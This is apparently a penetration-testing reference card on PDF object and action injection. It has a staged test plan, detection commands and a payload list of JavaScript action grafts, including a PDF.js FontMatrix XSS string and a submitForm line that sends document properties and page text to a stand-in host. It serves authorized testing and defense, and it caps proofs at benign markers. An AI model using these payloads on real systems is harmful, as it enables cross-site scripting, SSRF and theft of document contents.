# PDF Injection (object/action injection in generated PDFs)

`pentesting-web/xss-cross-site-scripting/pdf-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/pdf-injection.md)

> When user input is reflected unescaped inside a generated PDF string/dictionary, you can break out and graft action dictionaries or whole objects to run PDF JavaScript, perform SSRF/blind callbacks, steal document content, or pivot to origin XSS / Acrobat trusted-function RCE.

## Fire when you see (fingerprints)
- User-controlled value reflected inside a PDF ( ... ) string, /URI ( ... ), /JS ( ... ), or a field/annotation dictionary
- Server-side PDF generation / HTML-to-PDF pipeline, invoice/report/ticket PDF exports
- Library helper calls like addJS(...), createAnnotation(...), dictionary setters
- Viewer context: Acrobat/Reader (rich JS API), Chrome/Edge PDFium (limited), Firefox/PDF.js
- PDF.js embedded in web app (pdfjs-dist <= 4.1.392; Firefox <126 / ESR <115.11)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* set a unique marker in a user field that appears in a generated PDF (invoice/receipt/ticket/report), generate + download, and locate the marker inside a PDF `( … )` string / `/URI` / field dict. *expect:* marker present in the PDF STRUCTURE (not merely rasterized). *→* pass: P1 · fail: value is image-rasterized or hard-escaped, stop.
- [P0.2] controlled account; proxy on; identify the generator (PDF `/Producer`, HTML-to-PDF vs jsPDF/ReportLab) and the viewer context (Acrobat rich-JS / Chrome-Edge PDFium limited / embedded PDF.js); baseline = a `qpdf`-normalized copy of a clean PDF.

**P1 · Surface mapping**
- [P1.1] List every user value that lands in a generated PDF — name, billing/company, address, order note, coupon, title/filename — and map each to its sink type (plain string vs `/URI` vs annotation/widget vs metadata). One line per sink.
- [P1.2] Note the viewer(s) the app ships/embeds (Acrobat vs browser PDFium vs PDF.js) and the PDF.js version if embedded (pdfjs-dist ≤4.1.392 / Firefox<126) — this sets the reachable ceiling.

**P2 · Detection probes**
- [P2.1] *do:* inject a single unescaped `(`, then `)`, then `\` into the reflected field; generate; normalize `qpdf --qdf --object-streams=disable` and inspect with `pdfid.py` / `pdf-parser.py` / `rg '/URI|/JS|/AA|/OpenAction|/Subtype /Widget'` (ref Detection). *expect:* structure breaks / object offsets shift / your char lands raw = break-out possible. *→* pass: P3 · fail: `\(` escaped or hex `<…>` string = not injectable, next sink.
- [P2.2] *do:* classify the sink — does the field feed a `/URI` link, a plain text string, or an annotation/widget? *expect:* identifies which break-out grammar applies (link vs object vs widget). *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* deterministic break-out — close the original string/dict and graft a minimal benign action; baseline (escaped marker) vs modified (unescaped break-out) (ref Payloads `/OpenAction << /S /JavaScript /JS (app.alert(1)) >>`). *expect:* pdf-parser shows YOUR grafted object/action present AND the viewer runs it on open (benign `app.alert`). *→* pass: P4. floor: `app.alert` proves only that the viewer runs embedded PDF JS — NOT origin DOM JS.

**P4 · Exploitation ladder**
- [P4.1] *do:* Link/URI break-out → `/A << /S /JavaScript /JS (…) >>`, or OpenAction / `/AA` on-open/hover action (ref Payloads). *expect:* the JS action fires in the viewer. floor: benign marker.
- [P4.2] *do:* Widget/AcroForm upgrade — `/Subtype /Widget` + fake `/Parent /FT /Btn` (ref Payloads) to run JS under restrictive browser viewers. *expect:* action fires in Chrome/Edge PDFium where naive `/JS` was ignored.
- [P4.3] *do:* blind SSRF/callback — injected widget/text field + `this.submitForm('https://<your-OOB>')`. *expect:* OOB hit from the rendering/opening context. floor: your own OOB listener, low volume — no internal network sweep.
- [P4.4] *do:* content theft of YOUR OWN document — loop `getPageNthWord` across `numPages`, exfil via `submitForm` to your OOB (ref Exploitation). *expect:* your own doc text arrives OOB. floor: your own document only; stop at proof.

**P5 · Escalation & chaining**
- [P5.1] Embedded vulnerable PDF.js → CVE-2024-4367 FontMatrix injection (`/FontMatrix [1 2 3 4 5 (0\); alert\('pwned')]`, ref Payloads) = arbitrary JS in PDF.js context → stored XSS on the embedding web origin. Pivot: app renders attacker PDF inline and `isEvalSupported≠false`. Chain → xss / ATO.
- [P5.2] Acrobat trusted-function escalation (prototype-pollution → `app.trustedFunction` → file read + URL launch in privileged JS). floor: NOT native OS/root exec — demonstrate a benign read of a non-sensitive local file in YOUR OWN test viewer, then stop. Chains (Related): `nodejs-proto`; jsPDF `addJS()` CVE-2026-25755 library-helper injection; HTML-to-PDF file reads (`file-inclusion`); ReportLab/xhtml2pdf CVE-2023-33733.

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: clean normalized PDF + injected normalized PDF + the exact field value changed + pdf-parser output showing your grafted object/action + viewer screenshot of the benign alert OR the OOB-listener hit (redacted) + raw generation request + HAR. Run the 8-gate. Severity = ceiling actually reached: `app.alert` in viewer = Low/Info (proves PDF-JS only, per Notes); SSRF / content-theft via submitForm = Med/High; PDF.js origin XSS→ATO = High/Critical; Acrobat privileged file-read = High (NOT RCE/root). Don't call viewer-JS "origin XSS" unless PDF.js origin exec actually landed.

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control (generator escapes `\()`, uses hex `<…>` strings, strips `/OpenAction`//AA//Launch//SubmitForm, or patched PDF.js/jsPDF) with the sink + viewer + evidence ref to this card's `## Live results` and engagement memory. Refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** on a replay, baseline (escaped marker, no break-out) vs modified (unescaped break-out) — `pdf-parser`/`pdfid` on the `qpdf`-normalized output shows YOUR grafted object/action present where the baseline has none, AND the target viewer runs it on open/click/hover: a benign marker EXECUTES (PDF-JS `app.alert`/console in the viewer; or, for the PDF.js origin-XSS rung, a benign DOM marker `window.__x`/`console.log` in the EMBEDDING web origin). Blind SSRF/exfil rungs: a unique-token OOB callback from the rendering/opening context. The structure-breakout + execution pair, not the value merely appearing, is the signal.
- **Success shapes:** `/OpenAction` JS-on-open · `/A << /S /JavaScript >>` JS-on-click · `/AA` `/O`(open) `/E`(mouse-enter) additional-actions · `/A /S /URI` basic OOB · widget/AcroForm upgrade `/Subtype /Widget` + fake `/Parent /FT /Btn` (fires under restrictive browser PDFium where naive `/JS` is ignored) · `this.submitForm('https://<OOB>')` blind SSRF/exfil · `getPageNthWord`×`numPages` content theft · new-object injection via raw line breaks (`\nendobj\n… obj`) · CVE-2024-4367 PDF.js `/FontMatrix [1 2 3 4 5 (0\); …]` → arbitrary JS in PDF.js → stored XSS on the embedding origin (Firefox<126 / ESR<115.11 · pdfjs-dist ≤4.1.392; `isEvalSupported=false` blocks it) · CVE-2026-25755 jsPDF `addJS()` paren-escape injection · Acrobat prototype-pollution→`app.trustedFunction` (privileged file-read/URL-launch, NOT native OS exec). Viewer context decides which fire — a miss in PDFium is not a negative for Acrobat/PDF.js.
- **Benign proof (floor):** benign marker only (`app.alert`/console in-viewer; DOM sentinel for the origin-XSS rung); your OWN OOB listener at low volume — no internal network sweep; content theft against YOUR OWN document only, stop at proof; Acrobat rung = benign read of a non-sensitive local file in your own test viewer then stop (NOT OS/root exec).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: `app.alert` in-viewer = Low/Info (proves PDF-JS/feature support only, not origin DOM JS); SSRF / own-document content theft via `submitForm` = Medium/High; PDF.js `FontMatrix` origin-XSS→session/ATO on the embedding origin = High/Critical; Acrobat privileged file-read = High (not RCE/root). Score the rung actually landed; precondition = the viewer/library + version + a reflected unescaped `(`/`)`/`\` sink.
- **Fallback:** clean deterministic oracle (grafted action present in the normalized PDF + benign marker executes in the viewer / DOM marker in the embedding origin / unique-token OOB callback for the blind rungs).

**Dedup:** per-input · key = {generated-PDF route-template × reflected sink type (plain `( )` string / `/URI` / annotation-widget / metadata) × viewer-or-library target} — each distinct sink+viewer is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Download the generated PDF and inspect, do not guess
- qpdf --qdf --object-streams=disable victim.pdf readable.pdf to normalize structure
- pdfid.py readable.pdf ; pdf-parser.py -search '/JS' -search '/AA' -search '/OpenAction' readable.pdf
- rg -n '/URI|/JS|/AA|/OpenAction|/Subtype /Link|/Subtype /Widget' readable.pdf to locate reflected sink
- Inject a single unescaped ( ) or \ into the reflected field and observe whether PDF structure breaks
- Distinguish PDF-feature support (app.alert) from PDF object injection from viewer vuln from true origin-JS


## Exploitation
- Link/URI break-out: close original /URI string then inject /A << /S /JavaScript /JS (...) >> action
- OpenAction JS-on-open, /A JS-on-click, /AA additional-actions (/O open/focus, /E mouse-enter/hover)
- Widget/AcroForm upgrade: turn annotation into /Subtype /Widget with fake /Parent /FT /Btn to make JS run in restrictive browser viewers (PortSwigger technique)
- New-object injection by inserting raw line breaks: \nendobj\n10 0 obj\n<<...>>\nendobj
- Blind SSRF/POST via injected widget/text field + this.submitForm(...)
- Content theft: loop getPageNthWord across numPages, exfil via submitForm
- Blind enumeration: for(i in this){try{this.submitForm('https://x.tld?'+i+'='+this[i])}catch(e){}}
- CVE-2024-4367 PDF.js FontMatrix injection → arbitrary JS in PDF.js context (stored XSS on embedding origin)
- CVE-2026-25755 jsPDF addJS() fails to escape parens → object injection via library helper
- Adobe Acrobat trusted-function escalation via prototype pollution (object-key→eval, object-vs-string confusion, undeclared privileged identifier via inherited Object.prototype getter) → app.trustedFunction registration, file read + URL launch in privileged JS context


## Escalation
- PDF JS → origin XSS when viewer is embedded (PDF.js FontMatrix)
- PDF JS → blind SSRF / document exfiltration via submitForm
- Acrobat privileged-context execution (arbitrary file read, URL launching) — NOT native OS command exec / root
- Chain hover/click action → staged content-theft → OOB exfil


## Bypasses
- App validates only the visible URL but not raw PDF string escaping → replace link with JS action
- Widget-with-fake-parent trick bypasses browser-viewer restrictions that ignore naive /JS (app.alert)
- FontMatrix [1 2 3 4 5 (0\); alert\('pwned')] bypasses PDF.js numeric assumption; isEvalSupported=false blocks it


## Payloads
```
/OpenAction << /S /JavaScript /JS (app.alert(1)) >>
(https://victim.internal/) ) /A << /S /JavaScript /JS (app.alert("PDF pwned")) >> /Next (
#)>> << /Type /Annot /Rect [0 0 900 900] /Subtype /Widget /Parent << /FT /Btn /T(a) >> /A << /S /JavaScript /JS (app.alert(1)) >>
/AA << /E << /S /JavaScript /JS (app.alert(1)) >> >>
/FontMatrix [1 2 3 4 5 (0\); alert\('pwned')]
doc.addJS("console.log('x');) >> /AA << /O << /S /JavaScript /JS (app.alert('Hacked')) >> >>")
```


## Tools
- qpdf
- pdfid.py / pdf-parser.py (Didier Stevens)
- ripgrep (rg)
- PortSwigger portable-data-exfiltration sample corpus
- PayloadsAllThePDFs
- malicious-pdf generator


## Notes
- Seeing app.alert(1) only proves the viewer runs embedded PDF JS/actions — NOT arbitrary DOM JS in the surrounding web origin.
- Most wins still start from one unescaped (, ), or \ inside a PDF string.
- High-value sinks: link annotations (/Subtype /Link,/A,/URI), widget/AcroForm (/AA,/FT), catalog actions (/OpenAction,/Names,/JavaScript), metadata that becomes annotation names/popups, library emit helpers.
- Audit desktop JS runtimes for: for...in keys reaching eval/Function, string methods on un-normalized values, undeclared identifiers in trusted helpers, inherited-property reads vs own-property checks, generic callback/stream adapters reachable from privileged registration APIs.
- Defensive tells: escaping \()  before string insertion, hex strings <...> for untrusted data, stripping /OpenAction//AA//Launch//SubmitForm//JavaScript, patched PDF.js/jsPDF.


## Related
- HTML-to-PDF file reads (file-inclusion)
- ReportLab/xhtml2pdf triple-bracket RCE CVE-2023-33733
- Prototype Pollution (nodejs-proto)
- PDF file analysis (forensic methodology)

